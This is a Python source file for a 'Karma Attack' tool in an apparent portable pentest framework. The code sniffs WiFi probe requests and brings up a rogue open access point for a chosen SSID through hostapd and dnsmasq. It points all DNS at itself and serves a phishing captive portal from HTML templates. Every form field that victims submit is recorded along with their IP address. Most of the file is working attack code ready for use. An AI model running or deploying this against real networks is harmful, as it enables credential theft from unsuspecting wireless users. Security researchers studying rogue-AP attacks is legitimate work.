"""
Karma Attack — probe-driven rogue AP with captive portal.

Flow:
  1. Monitor mode: sniff probe requests, rank SSIDs by frequency
  2. User selects top SSID → launch hostapd (open AP) + dnsmasq (DHCP/DNS)
  3. iptables redirects all HTTP to embedded captive portal
  4. Credentials captured and stored via HAL storage

All subprocess calls go through hal.sys_exec(argv[]) — no shell=True ever.
Config files written to /tmp/flint_karma/ (cleaned up on deinit).
"""
from __future__ import annotations
from flint.core.i18n import N_, tr

import http.server
import json
import threading
import time
import urllib.parse
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Callable


from flint.core.dependency import Dependency
from flint.core.nav_mixin import NavigationMixin
from flint.core.tool import flint_tool
from flint.display.config import ScaledDraw
from flint.display.config import _default_font
from flint.display.theme import (
    ERROR,
    INFO,
    SUCCESS,
    WARNING,
)
from flint.ui.theme import Theme
from pixie.layout import text_row_height
from flint.ui.monitor_unavailable import MonitorGate
from flint.ui.key_hints import ACTION_BAR_H, HINT_H, render_action_bar, render_key_hints
from pixie.keys import KEY1, KEY2
from pixie.screens.param_screen import ParamDef, ParamScreen
from pixie.widgets import ScrollableTable, ROW_H

_ASSETS_DIR = Path(__file__).parent / "assets"


def _load_templates() -> dict[str, str]:
    return {
        p.stem: p.read_text(encoding="utf-8")
        for p in sorted(_ASSETS_DIR.glob("*.html"))
    }


_TEMPLATES: dict[str, str] = _load_templates()
_TEMPLATE_KEYS = list(_TEMPLATES.keys())

_SUCCESS_PAGE = (
    "<!DOCTYPE html><html><body>"
    "<h2>Connected!</h2><p>You are now connected.</p>"
    "</body></html>"
)

_GATEWAY_IP = "10.0.88.1"
_DHCP_START = "10.0.88.10"
_DHCP_END = "10.0.88.250"
_TMP_DIR = "/tmp/flint_karma"
_HOSTAPD_CONF = f"{_TMP_DIR}/hostapd.conf"
_DNSMASQ_CONF = f"{_TMP_DIR}/dnsmasq.conf"

# Custom flat header (title text at y=3, no gradient chrome); height derived
# from font metrics instead of a hand-picked literal (ADR-0020). Theme(), not
# pixie.tokens.TEXT_SIZE, is the source here — raw_color_guard bans tools/
# from importing raw tokens directly (Theme.font_size_xs == TEXT_SIZE["xs"]).
_HEADER_H = 3 + text_row_height(Theme().font_size_xs)
_PAD_X = 4
_PAD_Y = 2
_ROW_H = ROW_H  # ADR-0020: tracks pixie.widgets.scrollable_table's row height
_ROWS_VISIBLE = 8


class _PortalHandler(http.server.BaseHTTPRequestHandler):
    portal_html: str = ""
    capture_cb: Any = None

    def log_message(self, fmt: str, *args: object) -> None:
        pass

    def _send_html(self, body: str, code: int = 200) -> None:
        encoded = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(encoded)))
        self.end_headers()
        self.wfile.write(encoded)

    def do_GET(self) -> None:  # noqa: N802
        captive_paths = {
            "/generate_204", "/gen_204", "/hotspot-detect.html",
            "/ncsi.txt", "/connecttest.txt", "/redirect",
            "/success.txt", "/canonical.html",
        }
        if self.path in captive_paths:
            self.send_response(302)
            self.send_header("Location", f"http://{_GATEWAY_IP}/")
            self.end_headers()
            return
        self._send_html(self.__class__.portal_html)

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="replace")
        fields = dict(urllib.parse.parse_qsl(body))
        cb = self.__class__.capture_cb
        if cb is not None:
            cb(self.client_address[0], fields)
        self._send_html(_SUCCESS_PAGE)


@flint_tool
class KarmaTool(NavigationMixin):
    id = "karma"
    name = N_('Karma Attack')
    category = N_('WiFi')
    icon = chr(0xF0E7)  # fa-bolt
    help_text = N_('Responds to probe requests with a matching AP to lure clients.\n\n# Controls\nOK / 5  Launch the AP for the selected probe\n4       Watch: start / stop probe monitoring\nESC     Exit\n')
    dependencies = [
        Dependency(name="hostapd", required=True),
        Dependency(name="dnsmasq", required=True),
    ]

    cli_params: list[ParamDef] = [
        ParamDef(key="iface", label=tr('Iface'), type="string", default="wlan0"),
        ParamDef(key="template", label=tr('Portal'), type="enum",
                 default=_TEMPLATE_KEYS[0] if _TEMPLATE_KEYS else "default",
                 choices=_TEMPLATE_KEYS or ["default"]),
        ParamDef(key="ssid", label=tr('Target SSID'), type="string", default="",
                 description=tr('Launch the AP directly for this SSID; leave empty to only monitor probes')),
    ]

    def __init__(self) -> None:
        self._gate = MonitorGate()
        self._lock = threading.Lock()
        self._probes: dict[str, int] = {}       # ssid → count
        self._monitoring = False
        self._ap_running = False
        self._active_ssid: str | None = None
        self._credentials: list[dict] = []
        self._error: str | None = None
        self._ctx: Any = None
        self._http_server: http.server.HTTPServer | None = None

        self._param_screen: ParamScreen | None = None
        self._iface = "wlan0"
        self._template = _TEMPLATE_KEYS[0] if _TEMPLATE_KEYS else "google"

        self._selected_idx = 0
        self._attack_tab = 0       # 0=status, 1=creds table
        self._creds_scroll = 0
        self._table = ScrollableTable(
            columns=[tr('SSID'), tr('Probes')],
            col_widths=[220, 88],
        )

    def cli_run(
        self,
        ctx: Any,
        args: dict,
        emit: Callable[[dict], None],
        should_stop: Callable[[], bool],
    ) -> None:
        if self._monitoring or self._ap_running:
            emit({"type": "line", "text": "karma is already running"})
            return

        self._ctx = ctx
        self._iface = str(args.get("iface", self._iface))
        self._template = str(args.get("template", self._template))
        self._probes.clear()
        self._credentials = []
        self._error = None

        target_ssid = str(args.get("ssid", "")).strip()

        if target_ssid:
            self._active_ssid = target_ssid
            emit({"type": "line", "text": f"launching AP: ssid={target_ssid} iface={self._iface}"})
            threading.Thread(target=self._start_ap, args=(target_ssid,), daemon=True).start()

            reported = 0
            while self._ap_running and not should_stop():
                with self._lock:
                    creds = list(self._credentials)
                for entry in creds[reported:]:
                    emit({"type": "line",
                          "text": f"credential captured from {entry['ip']}: {entry['fields']}"})
                reported = len(creds)
                time.sleep(0.5)

            self._stop_ap()
            if self._error:
                emit({"type": "line", "text": f"error: {self._error}"})
            emit({"type": "result", "data": {"ssid": target_ssid, "credentials": self._credentials}})
            return

        emit({"type": "line", "text": f"monitoring probes on iface={self._iface}"})
        self._toggle_monitoring()

        while self._monitoring and not should_stop():
            time.sleep(0.5)

        if self._monitoring:
            self._toggle_monitoring()

        if self._error:
            emit({"type": "line", "text": f"error: {self._error}"})
        emit({"type": "result", "data": {"probes": self._sorted_ssids()}})

    # ------------------------------------------------------------------
    # Tool contract
    # ------------------------------------------------------------------

    def init(self, ctx: Any) -> None:
        self._gate.check(ctx)
        self._ctx = ctx
        self._error = None
        self._nav_init("CONFIG")
        self._selected_idx = 0
        self._attack_tab = 0
        self._creds_scroll = 0

        ifaces = ctx.hal.sys_net_interfaces() or ["wlan0"]
        default_iface = self._iface if self._iface in ifaces else ifaces[0]

        self._param_screen = ParamScreen(
            title=tr('Karma Attack'),
            params=[
                ParamDef(key="iface", label=tr('Iface'), type="iface",
                         default=default_iface, choices=ifaces),
                ParamDef(key="template", label=tr('Portal'), type="enum",
                         default=self._template, choices=_TEMPLATE_KEYS or ["default"]),
            ],
        )

    def deinit(self, ctx: Any) -> None:
        self._monitoring = False
        self._stop_ap()
        self._ctx = None

    def render(self, c: ScaledDraw, img, theme=None) -> None:
        if self._gate.blocked:
            self._gate.render(c, img, theme or Theme())
            return
        _t = theme or Theme()
        c.rectangle([(0, 0), (img.width, img.height)], fill=_t.bg)
        if self.current_view == "CONFIG":
            self._render_config(c, img, _t)
        elif self.current_view == "PROBES":
            self._render_probes(c, img, _t)
        else:
            self._render_attack(c, img, _t)

    def on_key(self, ctx: Any, key: str) -> str | None:
        if self._gate.blocked:
            return self._gate.on_key(ctx, key)
        if self.current_view == "CONFIG":
            return self._on_key_config(ctx, key)
        elif self.current_view == "PROBES":
            return self._on_key_probes(ctx, key)
        else:
            return self._on_key_attack(ctx, key)

    # ------------------------------------------------------------------
    # CONFIG
    # ------------------------------------------------------------------

    def _on_key_config(self, ctx: Any, key: str) -> str | None:
        if self._param_screen is None:
            return None
        result = self._param_screen.on_key(key)
        if result == "RUN":
            v = self._param_screen.values
            self._iface = str(v["iface"])
            self._template = str(v["template"])
            self._probes.clear()
            self._credentials = []
            self._error = None
            self._nav_push("PROBES")
            self._selected_idx = 0
        elif result == "BACK" or key == "BACK":
            return self._nav_pop()
        return None

    def _render_config(self, c: ScaledDraw, img, _t: Theme) -> None:
        if self._error:
            font = _default_font(_t.font_size_xs)
            self._render_header(c, img, tr('KARMA ATTACK'), _t)
            y = _HEADER_H + _PAD_Y + 4
            c.text((_PAD_X, y), tr('ERR: {value_0}').format(value_0=self._error[:44]), fill=ERROR, font=font)
            render_key_hints(c, img, [("OK", tr('Retry')), ("ESC", tr('Exit'))], text_color=_t.muted)
            return
        if self._param_screen is not None:
            self._param_screen.render(c, img, _t)

    # ------------------------------------------------------------------
    # PROBES
    # ------------------------------------------------------------------

    def _on_key_probes(self, ctx: Any, key: str) -> str | None:
        if key == KEY2:                 # slot 2 mirrors OK (Launch AP) — ADR-0022
            key = "OK"
        if key == KEY1:
            self._toggle_monitoring()
        elif key == "UP":
            self._selected_idx = max(0, self._selected_idx - 1)
            self._table.on_key("UP")
        elif key == "DOWN":
            with self._lock:
                max_idx = max(0, len(self._probes) - 1)
            self._selected_idx = min(self._selected_idx + 1, max_idx)
            self._table.on_key("DOWN")
        elif key == "OK":
            ssids = self._sorted_ssids()
            if ssids:
                idx = min(self._selected_idx, len(ssids) - 1)
                target = ssids[idx][0]
                self._active_ssid = target
                self._monitoring = False
                self._error = None
                self._nav_push("ATTACK")
                self._attack_tab = 0
                threading.Thread(target=self._start_ap, args=(target,), daemon=True).start()
        elif key == "BACK":
            self._nav_pop()
        return None

    def _render_probes(self, c: ScaledDraw, img, _t: Theme) -> None:
        font_sm = _default_font(_t.font_size_sm)
        font_xs = _default_font(_t.font_size_xs)

        self._render_header(c, img, tr('KARMA — PROBES'), _t)

        with self._lock:
            monitoring = self._monitoring

        status_color = INFO if monitoring else _t.muted
        status = tr('MONITORING') if monitoring else tr('IDLE')
        c.text((img.width - 80, 4), status, fill=status_color, font=font_sm)

        content_top = _HEADER_H + _PAD_Y
        content_bottom = img.height - ACTION_BAR_H - 1  # ADR-0023: this view always draws the action bar

        ssids = self._sorted_ssids()
        if not ssids:
            msg = tr('Scanning...') if monitoring else tr('TAB: start monitor')
            color = WARNING if monitoring else _t.muted
            c.text((_PAD_X, content_top + 20), msg, fill=color, font=font_xs)
        else:
            self._refresh_table()
            # 4th element is a height, not content_bottom's absolute y — the
            # table's own max_rows math (h // _ROW_H) was overestimating how
            # many rows fit, which could walk rows into the footer once
            # there were enough of them.
            rect = (0, content_top, img.width, content_bottom - content_top)
            self._table.render(c, img, rect)

        render_action_bar(c, img, [tr('Stop') if monitoring else tr('Watch'), tr('Launch')], base_centers=self._ctx.capabilities.action_slot_centers, key_labels=self._ctx.capabilities.action_slot_key_labels)   # keys 4, 5

    # ------------------------------------------------------------------
    # ATTACK
    # ------------------------------------------------------------------

    def _on_key_attack(self, ctx: Any, key: str) -> str | None:
        if key == "OK":
            self._ap_running = False
            self._stop_ap()
            self._nav_pop()
        elif key == "RIGHT":
            self._attack_tab = (self._attack_tab + 1) % 2
        elif key == "LEFT":
            self._attack_tab = (self._attack_tab - 1) % 2
        elif key == "BACK":
            self._ap_running = False
            self._stop_ap()
            self._nav_pop()
        elif key == "DOWN" and self._attack_tab == 1:
            with self._lock:
                max_offset = max(0, len(self._credentials) - 1)
            self._creds_scroll = min(self._creds_scroll + 1, max_offset)
        elif key == "UP" and self._attack_tab == 1:
            self._creds_scroll = max(0, self._creds_scroll - 1)
        return None

    def _render_attack(self, c: ScaledDraw, img, _t: Theme) -> None:
        if self._attack_tab == 0:
            self._render_attack_status(c, img, _t)
        else:
            self._render_creds_table(c, img, _t)

    def _render_attack_status(self, c: ScaledDraw, img, _t: Theme) -> None:
        font_sm = _default_font(_t.font_size_sm)
        font_xs = _default_font(_t.font_size_xs)
        tab_indicator = "●○" if self._attack_tab == 0 else "○●"
        self._render_header(c, img, tr('KARMA — AP {tab_indicator}').format(tab_indicator=tab_indicator), _t)

        y = _HEADER_H + _PAD_Y + 4
        ap_color = SUCCESS if self._ap_running else ERROR
        ap_text = "RUNNING" if self._ap_running else "STOPPED"
        c.text((_PAD_X, y), tr('Status: {ap_text}').format(ap_text=ap_text), fill=ap_color, font=font_sm)
        y += _ROW_H

        ssid_label = self._active_ssid or "—"
        c.text((_PAD_X, y), tr('SSID:   {ssid_label}').format(ssid_label=ssid_label), fill=_t.fg, font=font_xs)
        y += _ROW_H

        c.text((_PAD_X, y), tr('Portal: {value_0}').format(value_0=self._template), fill=_t.muted, font=font_xs)
        y += _ROW_H

        with self._lock:
            cred_count = len(self._credentials)
            last = self._credentials[-1] if self._credentials else None

        cred_color = WARNING if cred_count else _t.muted
        c.text((_PAD_X, y), tr('Creds:  {cred_count}').format(cred_count=cred_count), fill=cred_color, font=font_xs)
        y += _ROW_H

        if last:
            c.line([(_PAD_X, y), (img.width - _PAD_X, y)], fill=_t.muted)
            y += 4
            first_field = next(iter(last["fields"].items()), ("?", "?"))
            val_str = str(first_field[1])[:28]
            c.text((_PAD_X, y), tr('{value_0}: {val_str}').format(value_0=first_field[0], val_str=val_str), fill=WARNING, font=font_xs)

        if self._error:
            c.text((_PAD_X, img.height - HINT_H - _ROW_H - 2),
                      tr('ERR: {value_0}').format(value_0=self._error[:40]), fill=ERROR, font=font_xs)

        render_key_hints(c, img, [("OK", tr('Stop AP')), ("◄ ►", tr('Screens'))], text_color=_t.muted)

    def _render_creds_table(self, c: ScaledDraw, img, _t: Theme) -> None:
        font_xs = _default_font(_t.font_size_xs)
        tab_indicator = "○●"
        self._render_header(c, img, tr('KARMA — CREDS {tab_indicator}').format(tab_indicator=tab_indicator), _t)

        content_y = _HEADER_H
        content_h = img.height - _HEADER_H - HINT_H

        c.rectangle([0, content_y, img.width, content_y + _ROW_H], fill=_t.status_bg)
        c.text((_PAD_X, content_y + 2), tr('IP'), fill=_t.muted, font=font_xs)
        c.text((84, content_y + 2), tr('FIELD'), fill=_t.muted, font=font_xs)
        c.text((164, content_y + 2), tr('VALUE'), fill=_t.muted, font=font_xs)
        content_y += _ROW_H

        with self._lock:
            creds = list(self._credentials)

        rows: list[tuple[str, str, str]] = []
        for entry in creds:
            ip = entry["ip"]
            for k, v in entry["fields"].items():
                rows.append((ip, k[:10], str(v)[:18]))

        max_rows = max(1, (content_h - _ROW_H) // _ROW_H)
        visible = rows[self._creds_scroll: self._creds_scroll + max_rows]

        from flint.display.theme import BG_ELEVATED
        for i, (ip, field, val) in enumerate(visible):
            ry = content_y + i * _ROW_H
            bg = BG_ELEVATED if i % 2 == 0 else _t.status_bg
            c.rectangle([0, ry, img.width - 3, ry + _ROW_H - 1], fill=bg)
            c.text((_PAD_X, ry + 2), ip, fill=_t.fg, font=font_xs)
            c.text((84, ry + 2), field, fill=_t.fg, font=font_xs)
            c.text((164, ry + 2), val, fill=WARNING, font=font_xs)

        if not rows:
            c.text((_PAD_X, content_y + 6), tr('No credentials yet.'), fill=_t.muted, font=font_xs)

        render_key_hints(c, img, [("◄ ►", tr('Screens')), ("▲▼", tr('Scroll'))], text_color=_t.muted)

    # ------------------------------------------------------------------
    # Shared header
    # ------------------------------------------------------------------

    def _render_header(self, c: ScaledDraw, img, title: str, _t: Theme) -> None:
        font = _default_font(_t.font_size_sm)
        c.rectangle([(0, 0), (img.width, _HEADER_H)], fill=_t.status_bg)
        c.text((_PAD_X, 3), title, fill=_t.accent, font=font)
        c.line([(0, _HEADER_H), (img.width, _HEADER_H)], fill=_t.muted)

    # ------------------------------------------------------------------
    # Probe collection
    # ------------------------------------------------------------------

    def _toggle_monitoring(self) -> None:
        if self._monitoring:
            self._monitoring = False
        else:
            self._monitoring = True
            self._error = None
            threading.Thread(target=self._sniff_worker, daemon=True).start()

    def _sniff_worker(self) -> None:
        mon_iface = None
        try:
            mon_iface = self._ctx.hal.wifi_monitor_mode(self._iface)
            self._ctx.hal.wifi_sniff_probes(mon_iface, self._on_probe, lambda: not self._monitoring)
        except Exception as e:
            self._error = str(e)[:48]
        finally:
            self._monitoring = False
            if mon_iface is not None:
                try:
                    self._ctx.hal.wifi_disable_monitor_mode(mon_iface)
                except Exception:
                    pass

    def _on_probe(self, mac: str, ssid: str, rssi: "int | None") -> None:
        if not ssid or ssid == "Broadcast":
            return
        with self._lock:
            self._probes[ssid] = self._probes.get(ssid, 0) + 1

    def _sorted_ssids(self) -> list[tuple[str, int]]:
        with self._lock:
            items = list(self._probes.items())
        items.sort(key=lambda x: x[1], reverse=True)
        return items

    def _refresh_table(self) -> None:
        ssids = self._sorted_ssids()
        self._table.rows = [
            [ssid[:28], str(count)]
            for ssid, count in ssids
        ]

    # ------------------------------------------------------------------
    # AP lifecycle (runs in worker thread)
    # ------------------------------------------------------------------

    def _start_ap(self, ssid: str) -> None:
        try:
            self._setup_network(ssid)
            self._run_http_server()
        except Exception as exc:
            self._error = str(exc)[:60]
        finally:
            self._ap_running = False

    def _setup_network(self, ssid: str) -> None:
        hal = self._ctx.hal
        hal.sys_exec(["mkdir", "-p", _TMP_DIR])

        hostapd_conf = (
            f"interface={self._iface}\n"
            f"driver=nl80211\n"
            f"ssid={ssid}\n"
            "hw_mode=g\nchannel=6\nmacaddr_acl=0\nauth_algs=1\nignore_broadcast_ssid=0\n"
        )
        with open(_HOSTAPD_CONF, "w") as fh:
            fh.write(hostapd_conf)

        dnsmasq_conf = (
            f"interface={self._iface}\n"
            f"dhcp-range={_DHCP_START},{_DHCP_END},255.255.255.0,12h\n"
            f"dhcp-option=3,{_GATEWAY_IP}\n"
            f"dhcp-option=6,{_GATEWAY_IP}\n"
            f"address=/#/{_GATEWAY_IP}\n"
            "no-resolv\nno-poll\n"
        )
        with open(_DNSMASQ_CONF, "w") as fh:
            fh.write(dnsmasq_conf)

        hal.wifi_ap_up(self._iface, f"{_GATEWAY_IP}/24")

        code, out = hal.sys_exec(["hostapd", "-B", _HOSTAPD_CONF])
        if code != 0:
            raise RuntimeError(f"hostapd failed: {out[:80]}")

        code, out = hal.sys_exec([
            "dnsmasq", f"--conf-file={_DNSMASQ_CONF}",
            f"--pid-file={_TMP_DIR}/dnsmasq.pid",
        ])
        if code != 0:
            raise RuntimeError(f"dnsmasq failed: {out[:80]}")

        hal.wifi_nat_up(self._iface)

        self._ap_running = True

    def _run_http_server(self) -> None:
        portal_html = _TEMPLATES.get(self._template, next(iter(_TEMPLATES.values()), ""))

        class _Handler(_PortalHandler):
            pass

        _Handler.portal_html = portal_html
        _Handler.capture_cb = self._capture_credential

        try:
            self._http_server = http.server.HTTPServer(("0.0.0.0", 80), _Handler)
        except PermissionError:
            self._http_server = http.server.HTTPServer(("0.0.0.0", 8080), _Handler)

        self._http_server.timeout = 0.5
        while self._ap_running:
            self._http_server.handle_request()

    def _stop_ap(self) -> None:
        self._ap_running = False

        if self._http_server is not None:
            try:
                self._http_server.server_close()
            except Exception:
                pass
            self._http_server = None

        if self._ctx is None:
            return

        hal = self._ctx.hal
        hal.sys_exec(["pkill", "-f", "hostapd"])
        hal.sys_exec(["pkill", "-f", "dnsmasq"])
        hal.wifi_nat_down()
        hal.wifi_ap_down(self._iface)

        try:
            import os
            for fname in (_HOSTAPD_CONF, _DNSMASQ_CONF):
                try:
                    os.remove(fname)
                except OSError:
                    pass
        except Exception:
            pass

    # ------------------------------------------------------------------
    # Credential capture (called from HTTP handler thread)
    # ------------------------------------------------------------------

    def _capture_credential(self, ip: str, fields: dict) -> None:
        entry = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "ip": ip,
            "fields": fields,
        }
        with self._lock:
            self._credentials.append(entry)
        if self._ctx is not None:
            key = f"cred_{len(self._credentials)}"
            self._ctx.hal.storage_set(self._ctx, self.id, key, json.dumps(entry))
